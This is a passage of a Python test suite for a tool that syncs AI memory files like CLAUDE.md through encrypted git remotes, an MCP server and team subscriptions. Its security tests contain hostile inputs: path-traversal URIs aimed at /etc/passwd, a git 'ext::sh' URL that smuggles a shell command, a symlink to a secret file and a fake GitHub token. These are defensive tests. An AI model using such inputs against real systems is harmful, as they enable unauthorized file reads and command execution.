        self.assertIn(("conflict", "CLAUDE.md"), [(x.kind, x.rel) for x in acts])
        self.assertEqual((pc / "CLAUDE.md").read_text(), "- from c\n")  # never overwritten
        self.assertEqual((pc / "AGENTS.md").read_text(), "- agents from a\n")  # the remote's, restored
        backups = c.git("for-each-ref", "--format=%(objectname)", "refs/punk/before-join/").stdout.split()
        self.assertEqual(backups, [before])
        a.sync()
        self.assertTrue((a.records / other_id / "CLAUDE.md").is_file())  # only c had it: now shared

    def test_tampered_remote_leaves_the_store_alone(self):
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("x\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        a.sync()
        head = a.git("rev-parse", "HEAD").stdout
        evil = self.tmp / "evil"
        git("clone", "-q", "-b", "main", str(self.remote), str(evil), cwd=self.tmp)
        (evil / "punk-records.bundle.age").write_bytes(b"not an age file")
        git("commit", "-qam", "evil", cwd=evil)
        git("push", "-q", "origin", "main", cwd=evil)
        with self.assertRaises(PunkError) as e:
            a.sync()
        self.assertIn("decrypt", str(e.exception))
        self.assertEqual(a.git("rev-parse", "HEAD").stdout, head)

    def test_hooks_use_the_encrypted_remote(self):
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("from a session\n")
        a.track(pa)
        self.crypt(a).setup(str(self.remote))
        from punk_records import hooks
        code, _, err = hooks.run(a, "session-end", json.dumps({"cwd": str(pa)}))
        self.assertEqual(code, 0, err)
        self.assertEqual(self.remote_files(), ["punk-records.bundle.age", "punk-records.recipients"])

    def test_missing_age_needs_a_person(self):
        """#49, #50: without age on PATH, start restores from the local store and end saves locally;
        both say so and exit 2, and `punk sync` stops with a clear error, never a traceback."""
        a, pa = self.machine("a")
        (pa / "CLAUDE.md").write_text("from a\n")
        sid = a.track(pa)
        self.crypt(a).setup(str(self.remote))
        a.sync()
        git_dir = Path(shutil.which("git")).parent
        if shutil.which("age", path=str(git_dir)):  # e.g. both in /opt/homebrew/bin: link git alone
            bin_dir = self.tmp / "bin-without-age"
            bin_dir.mkdir()
            (bin_dir / "git").symlink_to(shutil.which("git"))
        else:  # git's own folder keeps what it needs next to it (Windows: git.exe and its DLLs)
            bin_dir = git_dir
        self.assertIsNone(shutil.which("age", path=str(bin_dir)))
        env = {**os.environ, "PATH": str(bin_dir), "PYTHONPATH": str(ROOT / "src")}

        def punk(*args):
            r = subprocess.run([sys.executable, "-m", "punk_records", "--home", str(a.root), *args],
                               capture_output=True, text=True, env=env)
            return r.returncode, r.stderr

        code, err = punk("session", "start", "--project", str(pa))
        self.assertEqual(code, 2, err)
        self.assertIn("encryption needs age on PATH", err)
        self.assertNotIn("Errno", err)
        (pa / "CLAUDE.md").write_text("from a\nedited\n")
        code, err = punk("session", "end", "--project", str(pa))
        self.assertEqual(code, 2, err)
        self.assertIn("saved locally but not shared: encryption needs age on PATH", err)
        self.assertIn("edited", (a.root / "records" / sid / "CLAUDE.md").read_text())
        code, err = punk("sync")
        self.assertEqual(code, 2, err)
        self.assertIn("encryption needs age on PATH", err)
        self.assertNotIn("Traceback", err)

    def test_cli(self):
        from contextlib import redirect_stderr, redirect_stdout
        from io import StringIO

        def run(*args):
            out, err = StringIO(), StringIO()
            with redirect_stdout(out), redirect_stderr(err):
                code = cli.main(["--home", str(self.tmp / "cli-store"), *args])
            return code, out.getvalue(), err.getvalue()

        self.assertEqual(run("init", "--no-global")[0], 0)
        code, out, _ = run("encrypt", "init", str(self.remote))
        self.assertEqual(code, 0)
        self.assertIn("age1", out)
        self.assertIn(str(self.key_a), out)
        code, out, _ = run("encrypt", "status")
        self.assertIn(str(self.remote), out)
        self.assertIn("age1", out)
        code, out, _ = run("status")
        self.assertIn("encrypted", out)
        self.assertEqual(run("encrypt", "add-recipient", "nope")[0], 2)


MODERN = {"io.modelcontextprotocol/protocolVersion": "2026-07-28",
          "io.modelcontextprotocol/clientInfo": {"name": "test", "version": "1"},
          "io.modelcontextprotocol/clientCapabilities": {}}


class TestMCPProtocol(Base):
    def setUp(self):
        super().setUp()
        self.store = Store(self.tmp / "s")
        self.store.init(track_global=False)
        self.p = self.project("app")
        (self.p / "CLAUDE.md").write_text("# rules\n- tabs\n")
        self.sid = self.store.track(self.p)
        self.store.save()

    def rpc(self, method, params=None, modern=False, allow_sync=False):
        params = dict(params or {})
        if modern:
            params["_meta"] = dict(MODERN)
        return handle(self.store, {"jsonrpc": "2.0", "id": 7, "method": method, "params": params},
                      allow_sync=allow_sync)

    def tool(self, name, **args):
        r = self.rpc("tools/call", {"name": name, "arguments": args})["result"]
        return [c["text"] for c in r["content"]], r["isError"]

    def test_legacy_initialize_negotiates_a_supported_version(self):
        r = self.rpc("initialize", {"protocolVersion": "2025-06-18"})["result"]
        self.assertEqual(r["protocolVersion"], "2025-06-18")
        self.assertEqual(set(r["capabilities"]), {"tools", "resources", "prompts"})
        r = self.rpc("initialize", {"protocolVersion": "1999-01-01"})["result"]
        self.assertEqual(r["protocolVersion"], "2025-11-25")  # newest legacy version, not an echo

    def test_modern_discover_and_version_checks(self):
        r = self.rpc("server/discover", modern=True)["result"]
        self.assertEqual(r["resultType"], "complete")
        self.assertEqual(r["supportedVersions"], ["2026-07-28"])
        self.assertEqual(r["_meta"]["io.modelcontextprotocol/serverInfo"]["name"], "punk-records")
        self.assertIn("prompts", r["capabilities"])
        r = self.rpc("tools/list", modern=True)["result"]
        self.assertEqual(r["resultType"], "complete")
        bad = handle(self.store, {"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {"_meta": {
            **MODERN, "io.modelcontextprotocol/protocolVersion": "2099-01-01"}}})
        self.assertEqual(bad["error"]["code"], -32022)
        self.assertEqual(bad["error"]["data"], {"supported": ["2026-07-28"], "requested": "2099-01-01"})
        meta = dict(MODERN)
        del meta["io.modelcontextprotocol/clientCapabilities"]
        bad = handle(self.store, {"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {"_meta": meta}})
        self.assertEqual(bad["error"]["code"], -32602)

    def test_resources_list_and_read(self):
        (self.store.records / self.sid / ".claude").mkdir()
        (self.store.records / self.sid / ".claude" / "napkin.md").write_text("napkin\n")
        self.store.commit("napkin")
        res = self.rpc("resources/list")["result"]["resources"]
        uris = {r["name"]: r["uri"] for r in res}
        self.assertEqual(uris[f"{self.sid}/CLAUDE.md"], "punk-records:///github.com%2Fme%2Fapp/CLAUDE.md")
        self.assertEqual(uris[f"{self.sid}/.claude/napkin.md"],
                         "punk-records:///github.com%2Fme%2Fapp/.claude/napkin.md")
        self.assertEqual({r["mimeType"] for r in res}, {"text/markdown"})
        c = self.rpc("resources/read", {"uri": uris[f"{self.sid}/CLAUDE.md"]})["result"]["contents"]
        self.assertEqual(c, [{"uri": uris[f"{self.sid}/CLAUDE.md"], "mimeType": "text/markdown",
                              "text": "# rules\n- tabs\n"}])
        self.assertEqual(self.rpc("resources/read", {"uri": "punk-records:///github.com%2Fme%2Fapp/nope.md"})
                         ["error"]["code"], -32002)  # legacy not-found code
        self.assertEqual(self.rpc("resources/read", {"uri": "punk-records:///github.com%2Fme%2Fapp/nope.md"},
                                  modern=True)["error"]["code"], -32602)
        for evil in ("punk-records:///github.com%2Fme%2Fapp/../../../etc/passwd",
                     "punk-records:///..%2F..%2Fetc/passwd", "file:///etc/passwd",
                     "punk-records:///github.com%2Fme%2Fapp/%2E%2E/%2E%2E/punk-state.json"):
            self.assertIn("error", self.rpc("resources/read", {"uri": evil}), evil)

    def test_resource_uris_reject_path_tricks_on_their_own(self):
        from punk_records.mcp import parse_uri, resource_uri
        self.assertEqual(parse_uri(resource_uri("github.com/me/app", ".claude/napkin.md")),
                         ("github.com/me/app", ".claude/napkin.md"))
        for evil in ("punk-records:///github.com%2Fme%2Fapp/../x.md", "punk-records:///github.com%2Fme%2Fapp/a/%2E%2E/x.md",
                     "punk-records:///..%2Fsecret/CLAUDE.md", "punk-records:///github.com%2Fme%2Fapp//etc/passwd",
                     "punk-records://host/sid/CLAUDE.md", "punk-records:///sid", "https://x/CLAUDE.md"):
            with self.assertRaises(PunkError, msg=evil):
                parse_uri(evil)

    def test_resources_are_paged(self):
        from unittest import mock
        for name in ("AGENTS.md", "GEMINI.md"):
            (self.store.records / self.sid / name).write_text("x\n")
        self.store.commit("more")
        with mock.patch("punk_records.mcp.PAGE_SIZE", 2):
            first = self.rpc("resources/list")["result"]
            second = self.rpc("resources/list", {"cursor": first["nextCursor"]})["result"]
        self.assertEqual(len(first["resources"]), 2)
        self.assertEqual(len(second["resources"]), 1)
        self.assertNotIn("nextCursor", second)
        self.assertIn("error", self.rpc("resources/list", {"cursor": "not-a-cursor"}))
        self.assertIn("error", self.rpc("resources/list", {"cursor": "-1"}))

    def test_context_prompt(self):
        prompts = self.rpc("prompts/list")["result"]["prompts"]
        self.assertEqual([p["name"] for p in prompts], ["punk-context"])
        r = self.rpc("prompts/get", {"name": "punk-context", "arguments": {"cwd": str(self.p)}})["result"]
        self.assertEqual(r["messages"][0]["role"], "user")
        self.assertIn("- tabs", r["messages"][0]["content"]["text"])
        os.environ["CLAUDE_PROJECT_DIR"] = str(self.p)  # what Claude Code sets for stdio servers
        r = self.rpc("prompts/get", {"name": "punk-context"})["result"]
        self.assertIn("- tabs", r["messages"][0]["content"]["text"])
        text, err = self.tool("get_context")
        self.assertFalse(err)
        self.assertIn("- tabs", text[0])
        self.assertEqual(self.rpc("prompts/get", {"name": "nope"})["error"]["code"], -32602)

    def test_write_memory_with_conflict_checks(self):
        text, err = self.tool("read_memory", satellite=self.sid, path="CLAUDE.md")
        self.assertFalse(err)
        self.assertEqual(text[0], "# rules\n- tabs\n")
        base = text[1].split("sha256=")[1].split(";")[0]
        # existing file without base: refused
        text, err = self.tool("write_memory", satellite=self.sid, path="CLAUDE.md", content="x\n")
        self.assertTrue(err)
        self.assertIn("read_memory", text[0])
        # correct base: written to the store and the project
        text, err = self.tool("write_memory", satellite=self.sid, path="CLAUDE.md",
                              content="# rules\n- spaces\n", base_sha256=base)
        self.assertFalse(err, text)
        self.assertEqual((self.p / "CLAUDE.md").read_text(), "# rules\n- spaces\n")
        # the same (now stale) base again: conflict, nothing changed
        text, err = self.tool("write_memory", satellite=self.sid, path="CLAUDE.md", content="y\n", base_sha256=base)
        self.assertTrue(err)
        self.assertIn("changed", text[0])
        self.assertEqual((self.p / "CLAUDE.md").read_text(), "# rules\n- spaces\n")
        # a new file needs no base
        text, err = self.tool("write_memory", satellite=self.sid, path="napkin.md", content="new\n")
        self.assertFalse(err, text)
        self.assertEqual((self.p / "napkin.md").read_text(), "new\n")
        # secrets and non-memory paths are refused
        self.assertTrue(self.tool("write_memory", satellite=self.sid, path="AGENTS.md",
                                  content="key ghp_" + "a" * 36 + "\n")[1])
        self.assertTrue(self.tool("write_memory", satellite=self.sid, path="run.sh", content="x")[1])

    def test_write_memory_refuses_over_unsaved_local_edits(self):
        base = self.tool("read_memory", satellite=self.sid, path="CLAUDE.md")[0][1].split("sha256=")[1].split(";")[0]
        (self.p / "CLAUDE.md").write_text("# rules\n- tabs\n- my unsaved edit\n")
        text, err = self.tool("write_memory", satellite=self.sid, path="CLAUDE.md", content="z\n", base_sha256=base)
        self.assertTrue(err)
        self.assertIn("unsaved", text[0])
        self.assertEqual((self.p / "CLAUDE.md").read_text(), "# rules\n- tabs\n- my unsaved edit\n")

    def test_write_memory_keeps_crlf_files_crlf(self):
        (self.p / "CLAUDE.md").write_bytes(b"a\r\nb\r\n")
        self.store.save()
        base = self.tool("read_memory", satellite=self.sid, path="CLAUDE.md")[0][1].split("sha256=")[1].split(";")[0]
        self.tool("write_memory", satellite=self.sid, path="CLAUDE.md", content="a\nc\n", base_sha256=base)
        self.assertEqual((self.p / "CLAUDE.md").read_bytes(), b"a\r\nc\r\n")

    def test_sync_is_opt_in(self):
        names = [t["name"] for t in self.rpc("tools/list")["result"]["tools"]]
        self.assertNotIn("sync", names)
        self.assertIn("write_memory", names)
        text, err = self.tool("sync")
        self.assertTrue(err)
        self.assertIn("--allow-sync", text[0])
        names = [t["name"] for t in self.rpc("tools/list", allow_sync=True)["result"]["tools"]]
        self.assertIn("sync", names)
        r = self.rpc("tools/call", {"name": "sync", "arguments": {}}, allow_sync=True)["result"]
        self.assertFalse(r["isError"])


class TestTeamBrain(Base):
    def setUp(self):
        super().setUp()
        # the team's store: org-wide rules plus notes for the same app
        self.team = Store(self.tmp / "team-store")
        self.team.init(machine="team", track_global=False)
        for sid, rel, text in (("global", ".claude/CLAUDE.md", "- team: write tests first\n"),
                               ("github.com/me/app", "CLAUDE.md", "- team: deploy with make ship\n")):
            f = self.team.records / sid / rel
            f.parent.mkdir(parents=True, exist_ok=True)
            f.write_text(text)
        sat = self.team.root / "satellites" / "github.com" / "me"
        sat.mkdir(parents=True)
        (sat / "app.json").write_text('{"name": "app", "kind": "project"}\n')  # as `punk track` writes it
        self.team.commit("team conventions")
        # my store and project
        self.store = Store(self.tmp / "s")
        self.store.init(track_global=False)
        self.p = self.project("app")
        (self.p / "CLAUDE.md").write_text("- me: tabs\n")
        self.sid = self.store.track(self.p)
        self.store.save()

    def team_brain(self):
        from punk_records.team import Team
        return Team(self.store)

    def test_context_includes_team_memories_read_only(self):
        self.team_brain().subscribe("acme", str(self.team.root))
        before = self.store.git("rev-parse", "HEAD").stdout
        ctx = self.store.context(self.p)
        order = [ctx.index(x) for x in ("- team: write tests first", "- team: deploy with make ship", "- me: tabs")]
        self.assertEqual(order, sorted(order))  # team general, then team project notes, then mine last
        self.assertLess(ctx.index("- team: deploy with make ship"), ctx.index("- me: tabs"))
        self.assertIn("@acme/github.com/me/app/CLAUDE.md", ctx)
        self.assertIn("read-only", ctx)
        # never written anywhere: not into my records, not into the project, no commit
        self.assertEqual(self.store.git("rev-parse", "HEAD").stdout, before)
        self.assertFalse((self.store.records / "global").exists())
        self.assertEqual(self.store.restore(), [])
        self.assertEqual((self.p / "CLAUDE.md").read_text(), "- me: tabs\n")
        self.assertEqual(self.store.save(), [])

    def test_team_notes_apply_to_projects_you_do_not_track(self):
        self.team_brain().subscribe("acme", str(self.team.root))
        self.store.untrack(self.sid, purge=True)
        ctx = self.store.context(self.p)  # matched by the checkout's git remote
        self.assertIn("- team: deploy with make ship", ctx)
        self.assertNotIn("- me: tabs", ctx)

    def test_search_labels_team_hits(self):
        self.team_brain().subscribe("acme", str(self.team.root))
        hits = [(s, r) for s, r, _, _ in self.store.search("make ship")]
        self.assertEqual(hits, [("@acme/github.com/me/app", "CLAUDE.md")])

    def test_sync_updates_subscriptions(self):
        self.team_brain().subscribe("acme", str(self.team.root))
        f = self.team.records / "global" / ".claude" / "CLAUDE.md"
        f.write_text(f.read_text() + "- team: no force pushes\n")
        self.team.commit("new rule")
        self.assertNotIn("no force pushes", self.store.context(self.p))
        self.store.sync()
        self.assertIn("no force pushes", self.store.context(self.p))

    def test_unreachable_subscription_never_blocks_sync(self):
        self.team_brain().subscribe("acme", str(self.team.root))
        import shutil
        shutil.move(str(self.team.root), str(self.tmp / "moved"))
        (self.p / "CLAUDE.md").write_text("- me: tabs\n- me: more\n")
        acts = self.store.sync()
        self.assertIn(("update", "CLAUDE.md"), [(a.kind, a.rel) for a in acts])
        self.assertTrue(any(a.sat == "@acme" and a.kind == "skipped" for a in acts), acts)
        self.assertIn("- team: write tests first", self.store.context(self.p))  # last fetched copy still used

    def test_subscribe_validation(self):
        t = self.team_brain()
        for name, url in (("acme", "ext::sh -c touch% /tmp/pwned"), ("acme", "fd::7"),
                          ("Bad Name", str(self.team.root)), ("../x", str(self.team.root))):
            with self.assertRaises(PunkError, msg=(name, url)):
                t.subscribe(name, url)
        plain = self.tmp / "plain"
        plain.mkdir()
        git("init", "-q", str(plain), cwd=self.tmp)
        (plain / "README.md").write_text("x")
        git("add", "-A", cwd=plain)
        git("commit", "-qm", "x", cwd=plain)
        with self.assertRaises(PunkError) as e:
            t.subscribe("plain", str(plain))
        self.assertIn("not a Punk Records store", str(e.exception))
        self.assertEqual(t.names(), [])
        t.subscribe("acme", str(self.team.root))
        with self.assertRaises(PunkError):
            t.subscribe("acme", str(self.team.root))
        t.unsubscribe("acme")
        self.assertEqual(t.names(), [])
        self.assertNotIn("team:", self.store.context(self.p))

    @unittest.skipUnless(can_symlink(), "symlinks not supported here")
    def test_hostile_team_store_cannot_reach_outside(self):
        (self.tmp / "secret.txt").write_text("my private key\n")
        os.symlink(str(self.tmp / "secret.txt"), self.team.records / "global" / "CLAUDE.md")
        big = self.team.records / "global" / "AGENTS.md"
        big.write_text("x" * 2_000_000)
        self.team.commit("hostile")
        self.team_brain().subscribe("acme", str(self.team.root))
        ctx = self.store.context(self.p)
        self.assertNotIn("my private key", ctx)  # symlink entries are ignored, never followed
        self.assertNotIn(str(self.tmp / "secret.txt"), ctx)  # not even the link's target path
        self.assertNotIn("x" * 1000, ctx)  # oversized files skipped
        self.assertFalse(any(self.store.records.rglob("*secret*")))

    def test_mcp_and_cli(self):
        from contextlib import redirect_stdout
        from io import StringIO
        out = StringIO()
        with redirect_stdout(out):
            self.assertEqual(cli.main(["--home", str(self.store.root), "subscribe", "acme", str(self.team.root)]), 0)
            self.assertEqual(cli.main(["--home", str(self.store.root), "subscriptions"]), 0)
        self.assertIn("acme", out.getvalue())
        self.assertIn(str(self.team.root), out.getvalue())
        r = handle(self.store, {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                                "params": {"name": "get_context", "arguments": {"cwd": str(self.p)}}})
        self.assertIn("make ship", r["result"]["content"][0]["text"])
        with redirect_stdout(StringIO()):
            self.assertEqual(cli.main(["--home", str(self.store.root), "unsubscribe", "acme"]), 0)
        self.assertEqual(cli.main(["--home", str(self.store.root), "unsubscribe", "acme"]), 2)

    def test_session_start_hook_updates_subscriptions(self):
        from punk_records import hooks
        self.team_brain().subscribe("acme", str(self.team.root))
        f = self.team.records / "global" / ".claude" / "CLAUDE.md"
        f.write_text(f.read_text() + "- team: hook fetched this\n")
        self.team.commit("new")
        code, out, _ = hooks.run(self.store, "session-start", json.dumps({"cwd": str(self.p)}))
        self.assertEqual((code, out), (0, ""))
        self.assertIn("hook fetched this", self.store.context(self.p))


class TestRoughEdges(Base):
    def run_cli(self, *args):
        from contextlib import redirect_stderr, redirect_stdout
        from io import StringIO
        out, err = StringIO(), StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            code = cli.main(["--home", str(self.tmp / "s"), *args])
        return code, out.getvalue(), err.getvalue()

    def test_git_passes_every_argument_to_git(self):
        from unittest import mock
        Store(self.tmp / "s").init(track_global=False)
        with mock.patch("punk_records.cli.subprocess.call", return_value=0) as call:
            self.assertEqual(self.run_cli("git", "--help")[0], 0)
            self.assertEqual(call.call_args[0][0][-1:], ["--help"])
            self.run_cli("git", "log", "-1", "--format=%s")
            self.assertEqual(call.call_args[0][0][-3:], ["log", "-1", "--format=%s"])
        with mock.patch("punk_records.cli.subprocess.call", return_value=0) as call:
            cli.main([f"--home={self.tmp / 's'}", "git", "-h"])
            self.assertEqual(call.call_args[0][0][-1:], ["-h"])

    def test_track_warns_about_huge_folders(self):
        from unittest import mock
        Store(self.tmp / "s").init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_text("x\n")
        for i in range(30):
            (p / f"f{i}.txt").write_text("x")
        code, _, err = self.run_cli("track", str(p))
        self.assertEqual((code, err), (0, ""))  # a normal project: no warning
        big = self.project("big", remote="git@github.com:me/big.git")
        for i in range(30):
            (big / f"f{i}.txt").write_text("x")
        with mock.patch("punk_records.cli.HUGE_FOLDER", 20):
            code, out, err = self.run_cli("track", str(big))
        self.assertEqual(code, 0)  # still tracked: a warning, not a refusal
        self.assertIn("tracking", out)
        self.assertIn("more than 20 files", err)

    def test_track_warns_about_the_home_folder(self):
        Store(self.tmp / "s").init(track_global=False)
        code, _, err = self.run_cli("track", os.environ["HOME"])
        self.assertEqual(code, 0)
        self.assertIn("home folder", err)


class TestJsonOutput(Base):
    """Machine-readable output for editor integrations (the VS Code extension)."""

    def setUp(self):
        super().setUp()
        self.store = Store(self.tmp / "s")
        self.store.init(track_global=False)
        self.p = self.project("app")
        (self.p / "CLAUDE.md").write_text("v1\n")
        self.sid = self.store.track(self.p)
        self.store.save()

    def run_cli(self, *args):
        from contextlib import redirect_stderr, redirect_stdout
        from io import StringIO
        out, err = StringIO(), StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            code = cli.main(["--home", str(self.store.root), *args])
        return code, out.getvalue(), err.getvalue()

    def test_status_json(self):
        code, out, _ = self.run_cli("status", "--json")
        self.assertEqual(code, 0)
        data = json.loads(out)
        self.assertEqual(data["version"], 1)
        self.assertEqual((data["save"], data["restore"], data["remote"]), ([], [], None))
        (self.p / "CLAUDE.md").write_text("v2\n")
        (self.store.records / self.sid / "napkin.md").write_text("from elsewhere\n")
        self.store.commit("other machine")
        data = json.loads(self.run_cli("status", "--json")[1])
        self.assertEqual(data["save"], [{"kind": "update", "satellite": self.sid, "path": "CLAUDE.md", "note": ""}])
        self.assertEqual(data["restore"], [{"kind": "add", "satellite": self.sid, "path": "napkin.md", "note": ""}])
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        git("remote", "add", "origin", str(remote), cwd=self.store.root)
        self.assertEqual(json.loads(self.run_cli("status", "--json")[1])["remote"],
                         {"kind": "git", "url": str(remote)})

    def test_list_json(self):
        team = Store(self.tmp / "team")
        team.init(machine="team", track_global=False)
        (team.records / "global").mkdir(parents=True)
        (team.records / "global" / "CLAUDE.md").write_text("- team rule\n")
        team.commit("team")
        from punk_records.team import Team
        Team(self.store).subscribe("acme", str(team.root))
        code, out, _ = self.run_cli("list", "--json")
        self.assertEqual(code, 0)
        data = json.loads(out)
        self.assertEqual(data["version"], 1)
        self.assertEqual(data["satellites"], [{"id": self.sid, "kind": "project", "name": "app",
                                               "local_path": str(self.p.resolve()), "memories": ["CLAUDE.md"]}])
        self.assertEqual(data["subscriptions"], [{"name": "acme", "url": str(team.root),
                                                  "satellites": [{"id": "global", "memories": ["CLAUDE.md"]}]}])

    def test_show_reads_team_memories(self):
        team = Store(self.tmp / "team")
        team.init(machine="team", track_global=False)
        (team.records / "global").mkdir(parents=True)
        (team.records / "global" / "CLAUDE.md").write_text("- team rule\n")
        team.commit("team")
        from punk_records.team import Team
        Team(self.store).subscribe("acme", str(team.root))
        self.assertEqual(self.run_cli("show", "@acme/global", "CLAUDE.md")[:2], (0, "- team rule\n"))
        self.assertEqual(self.run_cli("show", "@nope/global", "CLAUDE.md")[0], 2)


if __name__ == "__main__":
    unittest.main()
